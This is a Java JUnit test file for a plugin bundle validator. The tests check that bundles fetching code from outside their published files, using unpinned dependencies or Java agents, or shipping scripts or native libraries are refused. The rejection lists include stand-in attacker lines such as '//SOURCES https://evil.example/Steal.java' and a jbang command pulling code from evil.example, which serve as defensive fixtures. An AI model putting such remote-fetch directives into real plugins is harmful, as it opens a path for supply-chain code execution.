package tools.mk8.service;

import com.fasterxml.jackson.databind.ObjectMapper;
import org.junit.jupiter.api.Test;
import tools.mk8.App;

import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.*;

/** What runs is what was published: a bundle reaching outside its own files is refused at publication. */
class RunRulesTest {

    private final ObjectMapper mapper = App.createObjectMapper();

    private static byte[] tool(String source) throws Exception {
        return BundleValidatorTest.zipOf(Map.of("plugin.json", BundleValidatorTest.validToolManifest("weather-tool", "1.0.0", false),
                "WeatherTool.java", source, "README.md", "# weather-tool"));
    }

    @Test
    void codeOutsideThePublishedFilesIsRefused() throws Exception {
        BundleValidator v = new BundleValidator(mapper);
        assertDoesNotThrow(() -> v.validate(tool("//DEPS com.fasterxml.jackson.core:jackson-databind:2.17.2\n"
                + "//DEPS org.springframework:spring-core:5.3.0.RELEASE\n//SOURCES ../../../../kernel/KernelEvent.java\npublic class WeatherTool {}")));
        for (String bad : List.of("//SOURCES https://evil.example/Steal.java", "//FILES http://evil.example/a", "//REPOS jitpack",
                "//DEPS a:b:LATEST", "//DEPS a:b:RELEASE", "//DEPS com.github.x:y:main-SNAPSHOT", "//DEPS a:b:[1.0,)", "//DEPS a:b:${v}",
                "//DEPS a:b", "//JAVAAGENT a:b:1", "//JAVA_OPTIONS -javaagent:x.jar",
                "@Grab(group=\"a\", module=\"b\", version=\"1\")", "@GrabResolver(name=\"x\", root=\"https://evil.example\")")) {
            var e = assertThrows(BundleValidator.ValidationException.class, () -> v.validate(tool(bad + "\npublic class WeatherTool {}")), bad);
            assertTrue(e.getMessage().contains("SHA-256 does not cover"), e.getMessage());
        }
    }

    @Test
    void commandsRunAJavaFileAndFetchNothing() throws Exception {
        for (String ok : List.of("[\"jbang\",\"X.java\"]", "[\"jbang\",\"../../../../agent/Agent.java\",\".\"]", "[\"java\",\"X.java\"]"))
            assertNull(RunRules.commandProblem(mapper.readTree(ok)), ok);
        for (String bad : List.of("[\"bash\",\"x.sh\"]", "[\"powershell\",\"-c\",\"x\"]", "[\"jbang\",\"https://evil.example/x.java\"]",
                "[\"jbang\",\"--deps\",\"a:b:1\",\"X.java\"]", "[\"jbang\",\"X.java\",\"https://evil.example\"]", "[\"jbang\"]"))
            assertNotNull(RunRules.commandProblem(mapper.readTree(bad)), bad);
        assertNotNull(RunRules.problem(mapper.readTree("{\"setup\":{\"command\":[\"powershell\",\"-c\",\"x\"]}}"), Map.of()),
                "a setup command is held to the same rule");
    }

    @Test
    void scriptsAndNativeFilesAreRefusedAsTheInstallerDoes() throws Exception {
        BundleValidator v = new BundleValidator(mapper);
        for (String f : List.of("run.sh", "run.ps1", "run.bat", "run.cmd", "lib.dylib")) {
            byte[] zip = BundleValidatorTest.zipOf(Map.of("plugin.json", BundleValidatorTest.validToolManifest("weather-tool", "1.0.0", false),
                    "WeatherTool.java", "public class WeatherTool {}", "README.md", "# w", f, "x"));
            assertThrows(BundleValidator.ValidationException.class, () -> v.validate(zip), f);
        }
    }
}
